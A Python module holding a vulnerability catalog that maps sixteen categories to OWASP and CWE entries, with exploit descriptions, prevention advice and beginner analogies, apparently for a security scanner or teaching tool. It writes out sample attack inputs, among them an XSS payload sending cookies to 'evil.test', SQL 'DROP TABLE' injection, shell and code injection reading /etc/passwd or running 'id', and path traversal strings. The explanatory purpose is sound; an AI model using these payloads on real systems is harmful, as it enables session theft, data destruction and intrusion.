"""Knowledge catalog of security vulnerability categories, OWASP Top 10 mappings,
detailed explanations, beginner-friendly explanations, and secure fix patterns.
"""

from __future__ import annotations

from dataclasses import dataclass


@dataclass(frozen=True)
class VulnMetadata:
    category: str
    owasp_category: str
    cwe_id: str
    default_severity: str
    what_is: str
    why_happens: str
    how_exploit: str
    damage: str
    prevention: str
    beginner_explanation: str


VULN_CATALOG: dict[str, VulnMetadata] = {
    "SQL Injection": VulnMetadata(
        category="SQL Injection",
        owasp_category="A03:2021 - Injection",
        cwe_id="CWE-89",
        default_severity="Critical",
        what_is="SQL Injection occurs when untrusted user input is concatenated or formatted directly into a database query.",
        why_happens="The application builds SQL statements using string concatenation (+, f-strings, % formatting) instead of parameterized placeholders.",
        how_exploit="An attacker enters SQL syntax such as `' OR '1'='1` or `'; DROP TABLE users;--` into an input field to alter query logic.",
        damage="Full database read/dump, authentication bypass, tampering or deletion of records, and potential OS command execution.",
        prevention="Always use parameterized queries / prepared statements (e.g., `cursor.execute('SELECT ... WHERE id = ?', (user_id,))`) or an ORM.",
        beginner_explanation="Imagine filling out a paper form where anything you write is treated as an official instruction to the bank vault. Parameterized queries put user input inside a locked box so it is only treated as text, never as a SQL command.",
    ),
    "Cross-Site Scripting (XSS)": VulnMetadata(
        category="Cross-Site Scripting (XSS)",
        owasp_category="A03:2021 - Injection",
        cwe_id="CWE-79",
        default_severity="High",
        what_is="XSS occurs when untrusted data is rendered in a web page or DOM without proper HTML escaping or sanitization.",
        why_happens="Functions like `innerHTML`, `document.write`, `dangerouslySetInnerHTML`, or unescaped template strings insert raw input as executable HTML/JS.",
        how_exploit="An attacker injects `<script>fetch('https://evil.test/?c='+document.cookie)</script>` via a comment, profile field, or URL parameter.",
        damage="Session cookie theft, account hijacking, keylogging, phishing overlays, and unauthorized actions as the victim user.",
        prevention="Use `textContent` instead of `innerHTML`, rely on auto-escaping templates, sanitize rich HTML with DOMPurify, and enforce a Content Security Policy (CSP).",
        beginner_explanation="XSS is like slipping a hidden remote-control script inside a message board post. When someone else views the post, their browser runs your script by mistake. Using safe text rendering turns scripts into harmless plain words.",
    ),
    "Cross-Site Request Forgery (CSRF)": VulnMetadata(
        category="Cross-Site Request Forgery (CSRF)",
        owasp_category="A01:2021 - Broken Access Control",
        cwe_id="CWE-352",
        default_severity="Medium",
        what_is="CSRF tricks an authenticated user's browser into submitting an unintended state-changing request to a web application.",
        why_happens="State-changing forms or endpoints lack anti-CSRF tokens, or cookies are configured without `SameSite` protections, or CORS is overly permissive (`*` with credentials).",
        how_exploit="An attacker hosts a hidden HTML form on an external website that auto-submits a POST request (e.g., changing password or transferring funds) while the victim is logged in.",
        damage="Unauthorized password/email changes, financial transfers, privilege changes, or data modification on behalf of logged-in victims.",
        prevention="Include cryptographic anti-CSRF tokens on every state-changing form/endpoint and set `SameSite=Lax` or `SameSite=Strict` on session cookies.",
        beginner_explanation="Because browsers automatically attach your login cookie to requests, a malicious website can secretly press 'Transfer Money' on another tab for you. A CSRF token acts like a secret handshake that only the real website knows.",
    ),
    "Command Injection": VulnMetadata(
        category="Command Injection",
        owasp_category="A03:2021 - Injection",
        cwe_id="CWE-78",
        default_severity="Critical",
        what_is="Command Injection happens when untrusted input is passed into a system shell (`os.system`, `subprocess(..., shell=True)`, `child_process.exec`, `Runtime.exec`).",
        why_happens="Invoking a shell interpreter parses metacharacters (`;`, `&&`, `|`, backticks) inside user-supplied strings.",
        how_exploit="An attacker submits `file.txt; cat /etc/passwd` or `&& whoami` to execute arbitrary OS commands on the server.",
        damage="Complete server compromise, sensitive file theft, ransomware deployment, and lateral movement inside the network.",
        prevention="Avoid `shell=True` and `os.system`. Pass commands and arguments as a list (`subprocess.run(['ls', path], shell=False)`) and validate inputs against strict allowlists.",
        beginner_explanation="Passing user text to a command shell is like letting a visitor type directly into your server's terminal. Passing an argument list without a shell forces the OS to treat the input strictly as a filename or argument.",
    ),
    "Code Injection": VulnMetadata(
        category="Code Injection",
        owasp_category="A03:2021 - Injection",
        cwe_id="CWE-94",
        default_severity="Critical",
        what_is="Code Injection occurs when user-controlled strings are dynamically evaluated as programming code (`eval`, `exec`, `Function()`).",
        why_happens="Developers use `eval()` or `exec()` to parse math expressions, JSON, or dynamic expressions instead of safe parsers.",
        how_exploit="An attacker sends `__import__('os').system('id')` in Python or `process.exit()` in Node.js to execute arbitrary code.",
        damage="Remote code execution (RCE), data exfiltration, and full application takeover.",
        prevention="Never pass untrusted data to `eval()` or `exec()`. Use `ast.literal_eval()` or `json.loads()` for data parsing.",
        beginner_explanation="`eval()` runs any text as live Python/JavaScript code. If a user controls that text, they control your program. Use `json.loads()` or `ast.literal_eval()` to read data safely without running code.",
    ),
    "Insecure Deserialization": VulnMetadata(
        category="Insecure Deserialization",
        owasp_category="A08:2021 - Software and Data Integrity Failures",
        cwe_id="CWE-502",
        default_severity="Critical",
        what_is="Insecure deserialization happens when untrusted binary or serialized objects (`pickle`, `yaml.load`, Java `ObjectInputStream`) are reconstructed without validation.",
        why_happens="`pickle.loads()` and unsafe `yaml.load()` can instantiate arbitrary classes and invoke `__reduce__` gadgets during decoding.",
        how_exploit="An attacker crafts a malicious pickle or YAML payload that executes shell commands as soon as the server deserializes it.",
        damage="Immediate remote code execution and server takeover.",
        prevention="Use `json.loads()` for untrusted data, `yaml.safe_load()` for YAML, and avoid `pickle` or `marshal` for external inputs.",
        beginner_explanation="Opening an untrusted `pickle` or unsafe YAML file is like opening a package that automatically triggers a built-in machine when unwrapped. Always use plain JSON or `yaml.safe_load()` for untrusted data.",
    ),
    "Hardcoded Passwords": VulnMetadata(
        category="Hardcoded Passwords",
        owasp_category="A07:2021 - Identification and Authentication Failures",
        cwe_id="CWE-798",
        default_severity="High",
        what_is="Hardcoded passwords, API keys, tokens, or cryptographic secrets are embedded directly in source code.",
        why_happens="Developers put credentials directly in code for quick testing and forget to move them to environment variables or a secret manager.",
        how_exploit="Anyone who reads the Git repository, decompiles the app, or views leaked source code gains immediate access to databases or third-party APIs.",
        damage="Unauthorized database/API access, cloud billing abuse, and lateral compromise.",
        prevention="Load secrets from environment variables (`os.environ.get(...)`) or a dedicated secrets vault and keep `.env` files out of version control.",
        beginner_explanation="Writing a password inside your code is like taping your house key to the front door. Anyone who sees the code gets the key. Store secrets in environment variables (`.env`) instead.",
    ),
    "Weak Password Handling": VulnMetadata(
        category="Weak Password Handling",
        owasp_category="A02:2021 - Cryptographic Failures",
        cwe_id="CWE-916",
        default_severity="High",
        what_is="Passwords are stored in plaintext, compared insecurely, or hashed with fast/broken algorithms like MD5 or SHA-1 without salt.",
        why_happens="Developers treat general-purpose checksums (`hashlib.md5`, `sha1`, unsalted `sha256`) as password hashes.",
        how_exploit="Attackers use precomputed rainbow tables or fast GPU brute-forcing (billions of MD5 guesses/sec) to recover user passwords from a leaked database.",
        damage="Mass user account compromise and credential stuffing attacks across other sites.",
        prevention="Use a slow, salted memory-hard or key-derivation function such as Argon2, bcrypt, or `hashlib.pbkdf2_hmac` / `scrypt` with high iterations and `hmac.compare_digest`.",
        beginner_explanation="MD5 and SHA-1 are built to be super fast, which means hackers can guess millions of passwords per second. Use `bcrypt`, `Argon2`, or `pbkdf2_hmac` with a random salt to slow attackers down.",
    ),
    "Insecure Cryptography": VulnMetadata(
        category="Insecure Cryptography",
        owasp_category="A02:2021 - Cryptographic Failures",
        cwe_id="CWE-327",
        default_severity="High",
        what_is="Use of broken cryptographic algorithms (MD5, SHA-1, DES, RC4, ECB mode), predictable PRNGs (`random` instead of `secrets`), or disabled TLS verification (`verify=False`).",
        why_happens="Legacy defaults or copy-pasted examples disable SSL certificate checks or choose weak ciphers.",
        how_exploit="Attackers intercept TLS traffic via Man-in-the-Middle attacks when `verify=False`, or predict reset tokens generated with `random.randint()`.",
        damage="Eavesdropping on sensitive data, forged authentication tokens, and tampered communications.",
        prevention="Use SHA-256/SHA-3 for integrity, AES-GCM for encryption, `secrets` module for tokens, and always keep TLS certificate verification enabled (`verify=True`).",
        beginner_explanation="Weak crypto is like a padlock made of soft plastic, and `verify=False` is like turning off ID checks at the airport. Always use modern algorithms (`secrets`, `SHA-256`, `AES-GCM`) and keep SSL verification on.",
    ),
    "Insecure Authentication": VulnMetadata(
        category="Insecure Authentication",
        owasp_category="A07:2021 - Identification and Authentication Failures",
        cwe_id="CWE-287",
        default_severity="High",
        what_is="Authentication logic contains flaws such as hardcoded bypasses, weak JWT verification (`verify_signature=False`), missing auth checks, or predictable session tokens.",
        why_happens="Debug shortcuts, unverified JWT decoding, or comparing credentials with flawed logic slip into production.",
        how_exploit="Attackers forge unsigned JWT tokens (`alg: none`), reuse leaked debug credentials, or bypass login checks.",
        damage="Complete impersonation of admin or user accounts.",
        prevention="Always verify JWT signatures and algorithms explicitly, enforce strong session management, and remove debug auth bypasses.",
        beginner_explanation="If your app trusts an ID badge without checking the hologram (`verify_signature=False`), anyone can print a fake Admin badge. Always verify tokens and passwords properly.",
    ),
    "Path Traversal": VulnMetadata(
        category="Path Traversal",
        owasp_category="A01:2021 - Broken Access Control",
        cwe_id="CWE-22",
        default_severity="High",
        what_is="Path Traversal occurs when user-supplied filenames or paths are joined directly to filesystem operations without canonicalization and boundary checks.",
        why_happens="Using `open(base_dir + '/' + filename)` or `os.path.join(base_dir, user_input)` allows `../` sequences or absolute paths to escape the intended folder.",
        how_exploit="An attacker requests `../../../../etc/passwd` or `..\\..\\windows\\win.ini` to read or overwrite arbitrary files.",
        damage="Exposure of configuration files, source code, private keys, or arbitrary file overwrite.",
        prevention="Strip directory parts with `os.path.basename()`, resolve canonical paths with `Path.resolve()`, and verify `.is_relative_to(base_dir)`.",
        beginner_explanation="Imagine asking a librarian for a book named `'../../manager_safe/keys.txt'` and the librarian blindly walks out of the library room into the safe! Always strip folder paths and double-check that the resolved file stays inside your allowed folder.",
    ),
    "Insecure File Uploads": VulnMetadata(
        category="Insecure File Uploads",
        owasp_category="A04:2021 - Insecure Design",
        cwe_id="CWE-434",
        default_severity="High",
        what_is="File upload handlers accept files without validating extension allowlists, MIME/content type, size limits, or safe filename generation.",
        why_happens="Saving `file.filename` directly to disk without restriction lets attackers upload executable scripts or huge payloads.",
        how_exploit="An attacker uploads a `.php`, `.py`, `.html`, or oversized file, or uses `../` in the filename to overwrite server files.",
        damage="Remote code execution, stored XSS, disk exhaustion (DoS), and server file overwrite.",
        prevention="Enforce an explicit extension allowlist, cap file size, store files outside the web root with generated UUID filenames, and never execute uploaded files.",
        beginner_explanation="Letting users upload any file with any name is like letting strangers drop unknown boxes straight into your kitchen. Check the file type, limit its size, rename it safely, and never run it.",
    ),
    "Sensitive Data Exposure": VulnMetadata(
        category="Sensitive Data Exposure",
        owasp_category="A02:2021 - Cryptographic Failures",
        cwe_id="CWE-200",
        default_severity="Medium",
        what_is="Sensitive information (stack traces, debug mode, secrets in logs, insecure HTTP URLs, overly verbose error responses) is exposed to users or logs.",
        why_happens="Running frameworks with `debug=True` in production, logging passwords/tokens, or transmitting credentials over plain `http://`.",
        how_exploit="Attackers trigger errors to harvest internal paths, environment variables, and database schemas, or sniff unencrypted traffic.",
        damage="Information leakage that accelerates targeted attacks and compromises user privacy.",
        prevention="Disable `debug=True` in production, redact secrets from logs, use HTTPS everywhere, and return generic error messages to clients.",
        beginner_explanation="Leaving `debug=True` on in a live app is like leaving your blueprint and internal error diary taped to the shop window. Turn off debug mode and never print passwords or keys to logs.",
    ),
    "Improper Input Validation": VulnMetadata(
        category="Improper Input Validation",
        owasp_category="A03:2021 - Injection",
        cwe_id="CWE-20",
        default_severity="Medium",
        what_is="User-controlled inputs (query params, form fields, headers, URLs, buffer lengths) are accepted without type, length, format, or boundary validation.",
        why_happens="Trusting client-side validation or assuming inputs match expected formats, including unsafe C/C++ buffer functions (`strcpy`, `gets`, `sprintf`).",
        how_exploit="Attackers supply oversized strings (buffer overflow), malformed URLs (SSRF/open redirect), negative numbers, or unexpected types.",
        damage="Application crashes, memory corruption, SSRF, open redirects, or business-logic bypasses.",
        prevention="Validate all inputs server-side using strict schemas/allowlists, bounded functions (`strncpy`/`snprintf` in C), and explicit URL host checks.",
        beginner_explanation="Never assume a user will only type what you expect. Always check the length, format, and allowed values of every input on the server before using it.",
    ),
    "Buffer Overflow": VulnMetadata(
        category="Buffer Overflow",
        owasp_category="A06:2021 - Vulnerable and Outdated Components",
        cwe_id="CWE-120",
        default_severity="Critical",
        what_is="In C/C++, unbounded memory copy or input functions (`gets`, `strcpy`, `strcat`, `sprintf`, `scanf('%s')`) write past the end of a fixed-size buffer.",
        why_happens="Legacy C standard library functions do not accept a destination buffer size limit.",
        how_exploit="An attacker sends an input longer than the allocated array to overwrite stack return addresses or adjacent variables.",
        damage="Program crash (Denial of Service) or arbitrary native code execution.",
        prevention="Replace `gets` with `fgets`, `strcpy` with `strncpy`/`strlcpy`, `sprintf` with `snprintf`, and prefer `std::string` in C++.",
        beginner_explanation="Writing a 100-letter word into a 10-letter box overflows onto the rest of the table and corrupts the program's memory. Always use bounded functions like `fgets` and `snprintf`.",
    ),
    "Vulnerable Dependency": VulnMetadata(
        category="Vulnerable Dependency",
        owasp_category="A06:2021 - Vulnerable and Outdated Components",
        cwe_id="CWE-1104",
        default_severity="High",
        what_is="The project pins or uses a third-party package version with publicly known security vulnerabilities (CVEs).",
        why_happens="Dependencies are not updated regularly or lack automated advisory scanning.",
        how_exploit="Attackers scan for known vulnerable library versions and exploit published CVEs automatically.",
        damage="Varies by CVE: remote code execution, DoS, auth bypass, or prototype pollution.",
        prevention="Upgrade affected packages to patched versions and run dependency audits (`pip-audit`, `safety`, `npm audit`) in CI.",
        beginner_explanation="Using an outdated library with a known flaw is like building your house with a door lock that was recalled last year. Upgrade the package to the patched version.",
    ),
    "Security Misconfiguration": VulnMetadata(
        category="Security Misconfiguration",
        owasp_category="A05:2021 - Security Misconfiguration",
        cwe_id="CWE-16",
        default_severity="Medium",
        what_is="Insecure framework, server, permissions, or network defaults such as binding `0.0.0.0`, permissive `chmod 0777`, or wildcard CORS with credentials.",
        why_happens="Development settings are copied straight into production configuration.",
        how_exploit="Attackers abuse overly broad permissions, exposed interfaces, or cross-origin credential leakage.",
        damage="Unauthorized data access, privilege escalation, or local file tampering.",
        prevention="Apply least privilege (`chmod 0600`), restrict CORS origins explicitly, and bind local services safely.",
        beginner_explanation="Default or overly open settings (like giving every user full file permissions `0777`) make it easy for attackers to tamper with your app. Lock permissions down to only what is needed.",
    ),
}


def get_vuln_metadata(category: str) -> VulnMetadata:
    """Return catalog metadata for a vulnerability category, falling back cleanly."""
    if category in VULN_CATALOG:
        return VULN_CATALOG[category]
    return VULN_CATALOG["Improper Input Validation"]
